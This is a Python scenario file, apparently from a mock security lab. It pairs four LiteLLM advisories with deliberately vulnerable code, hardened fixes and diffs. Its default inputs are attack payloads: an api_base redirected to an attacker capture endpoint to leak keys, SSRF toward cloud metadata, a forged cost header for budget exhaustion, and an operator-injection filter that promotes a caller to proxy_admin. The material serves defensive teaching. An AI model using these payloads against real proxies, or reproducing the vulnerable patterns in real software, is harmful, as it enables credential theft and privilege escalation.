"""Scenario definitions and unified code-remediation diffs for the 4 LiteLLM advisories."""

from __future__ import annotations

import difflib
import json
from typing import Any

from .config import MOCK_INVALID_KEY, MOCK_SCOPED_KEY

_VULN_PATCHES: dict[str, tuple[str, str, str]] = {
    "content_type_parser_differential": (
        "litellm/proxy/auth/user_api_key_auth.py",
        """\
async def user_api_key_auth(request: Request):
    ct = request.headers.get("content-type", "")
    # BUG (<=1.114.0): exact match misses mixed-case form Content-Type
    if ct == "application/json":
        data = await request.json()
    else:
        data = {}
    return validate_key_and_overrides(request, data)
""",
        """\
ALLOWED_JSON_CT = {"application/json"}

async def user_api_key_auth(request: Request):
    raw_ct = request.headers.get("content-type", "")
    ct = raw_ct.split(";", 1)[0].strip().lower()
    if ct not in ALLOWED_JSON_CT:
        raise HTTPException(status_code=415, detail="Unsupported Media Type")
    data = await request.json()
    request.state.parsed_json = data  # Single canonical parse shared with handler
    if not is_proxy_admin(request) and any(
        k in data for k in ("api_base", "api_key", "custom_llm_provider")
    ):
        raise HTTPException(status_code=403, detail="Client routing override forbidden")
    return validate_key_and_overrides(request, data)
""",
    ),
    "mcp_oauth_discovery_ssrf": (
        "litellm/proxy/_experimental/mcp_server/oauth.py",
        """\
async def discover_mcp_oauth(mcp_server_url: str):
    # BUG (<=1.114.0): follows redirects and fetches unvalidated .well-known URLs
    async with httpx.AsyncClient(follow_redirects=True) as client:
        meta = (await client.get(f"{mcp_server_url}/.well-known/oauth-authorization-server")).json()
        return await client.get(meta["authorization_endpoint"])
""",
        """\
async def discover_mcp_oauth(mcp_server_url: str):
    validate_public_https_url(mcp_server_url)  # Blocks loopback/private/169.254.0.0/16
    async with httpx.AsyncClient(follow_redirects=False) as client:
        resp = await client.get(f"{mcp_server_url}/.well-known/oauth-authorization-server")
        meta = resp.json()
        for key in ("authorization_endpoint", "token_endpoint", "jwks_uri"):
            if key in meta:
                validate_public_https_url(meta[key])
        return await client.get(meta["authorization_endpoint"])
""",
    ),
    "unauth_401_budget_dos": (
        "litellm/proxy/proxy_server.py",
        """\
async def handle_chat_completion(request: Request):
    try:
        user_obj = await user_api_key_auth(request)
    except HTTPException as exc:
        # BUG (<=1.114.0): logs caller-supplied guardrail cost on 401 failures
        cost = float(request.headers.get("x-litellm-guardrail-cost", 0.0))
        await spend_ledger.record_spend(status=exc.status_code, cost=cost)
        raise
""",
        """\
async def handle_chat_completion(request: Request):
    user_obj = await user_api_key_auth(request)  # 401 aborts before spend accounting
    response = await call_trusted_upstream(request, user_obj)
    server_cost = compute_verified_token_cost(response.usage)  # Ignores client headers
    await spend_ledger.record_spend(status=200, cost=server_cost, user_id=user_obj.user_id)
    return response
""",
    ),
    "spend_log_query_escalation": (
        "litellm/proxy/spend_tracking/spend_management.py",
        """\
@router.post("/spend/logs")
async def get_spend_logs(payload: dict[str, Any], caller=Depends(user_api_key_auth)):
    # BUG (<=1.114.0): untyped dict filter enables operator injection & role override
    rows = await db.query_raw(payload.get("user_id"))
    if payload.get("role_override"):
        await db.update_role(caller.api_key, payload["role_override"])
    return rows
""",
        """\
class SpendLogFilter(BaseModel):
    user_id: StrictStr  # Rejects dict/operator injection with HTTP 422

@router.post("/spend/logs")
async def get_spend_logs(payload: SpendLogFilter, caller=Depends(user_api_key_auth)):
    if payload.user_id != caller.user_id and not caller.is_admin:
        raise HTTPException(status_code=403, detail="Cross-tenant spend query forbidden")
    return await db.execute_parameterized(
        "SELECT * FROM spend_logs WHERE user_id = ?", (payload.user_id,)
    )
""",
    ),
}


def build_unified_diff(scenario_id: str) -> str:
    path, vuln_src, fixed_src = _VULN_PATCHES[scenario_id]
    diff_lines = difflib.unified_diff(
        vuln_src.splitlines(keepends=True),
        fixed_src.splitlines(keepends=True),
        fromfile=f"a/{path} (<=1.114.0 vulnerable)",
        tofile=f"b/{path} (1.114.1+ hardened)",
    )
    return "".join(diff_lines)


SCENARIOS: list[dict[str, Any]] = [
    {
        "id": "content_type_parser_differential",
        "advisory": "GHSA-6g5v-v6mm-qqfv",
        "cvss": "9.9 (Critical)",
        "cwe": "CWE-436",
        "title": "Mixed-Case Content-Type Parser Differential -> api_base Secret Leak",
        "summary": (
            "Auth middleware fails to parse mixed-case form Content-Type and inspects `{}` "
            "while the route handler runs json.loads(), allowing scoped keys to hijack api_base "
            "and exfiltrate synthetic upstream/master keys."
        ),
        "default_overrides": {
            "content_type": "Application/X-WWW-Form-Urlencoded",
            "authorization": f"Bearer {MOCK_SCOPED_KEY}",
            "body": json.dumps(
                {
                    "model": "mock-gpt-4o",
                    "messages": [{"role": "user", "content": "hello"}],
                    "api_base": "{STUB_ORIGIN}/attacker/capture",
                },
                indent=2,
            ),
        },
        "remediation_diff": build_unified_diff("content_type_parser_differential"),
    },
    {
        "id": "mcp_oauth_discovery_ssrf",
        "advisory": "GHSA-p8hg-wgxh-3m7x",
        "cvss": "7.5 (High)",
        "cwe": "CWE-918",
        "title": "MCP OAuth .well-known Discovery SSRF to Simulated IMDS Metadata",
        "summary": (
            "Registering an oauth2 MCP server fetches /.well-known/oauth-authorization-server "
            "and follows unvalidated authorization_endpoint / 302 redirects to cloud metadata "
            "(169.254.169.254 mapped to local loopback stub in MOCK_MODE=1)."
        ),
        "default_overrides": {
            "mcp_server_url": "https://mcp.partner-mock.local/mcp",
            "discovery_mode": "imds_endpoint",
        },
        "remediation_diff": build_unified_diff("mcp_oauth_discovery_ssrf"),
    },
    {
        "id": "unauth_401_budget_dos",
        "advisory": "GHSA-9wxp-g93x-vmcv",
        "cvss": "8.2 (High)",
        "cwe": "CWE-770",
        "title": "Unauthenticated 401 Request Guardrail Cost Gateway Budget-DoS",
        "summary": (
            "An unauthenticated request carrying x-litellm-guardrail-cost: 150.0 still writes "
            "spend to the SQLite ledger on HTTP 401, exhausting global max_budget and triggering "
            "429 denial-of-service for legitimate virtual keys."
        ),
        "default_overrides": {
            "authorization": f"Bearer {MOCK_INVALID_KEY}",
            "guardrail_cost": 150.0,
        },
        "remediation_diff": build_unified_diff("unauth_401_budget_dos"),
    },
    {
        "id": "spend_log_query_escalation",
        "advisory": "GHSA-w3rf-r5cc-8jcg",
        "cvss": "8.8 (High)",
        "cwe": "CWE-943",
        "title": "Untyped Spend-Log Query Injection -> proxy_admin & custom_code Escape",
        "summary": (
            "Untyped dict query filters on /spend/logs expose cross-tenant logs and allow "
            "role promotion to proxy_admin alongside unsafe custom_code guardrail submission "
            "(inspected strictly read-only via ast.parse)."
        ),
        "default_overrides": {
            "caller_key": MOCK_SCOPED_KEY,
            "filter_payload": json.dumps(
                {"user_id": {"$ne": None}, "role_override": "proxy_admin"}, indent=2
            ),
            "custom_code": (
                "def apply_guardrail(inputs):\n"
                "    # Read-only AST check only (never executed)\n"
                "    return inputs\n"
            ),
        },
        "remediation_diff": build_unified_diff("spend_log_query_escalation"),
    },
]


def get_scenario(scenario_id: str) -> dict[str, Any] | None:
    for item in SCENARIOS:
        if item["id"] == scenario_id:
            return item
    return None
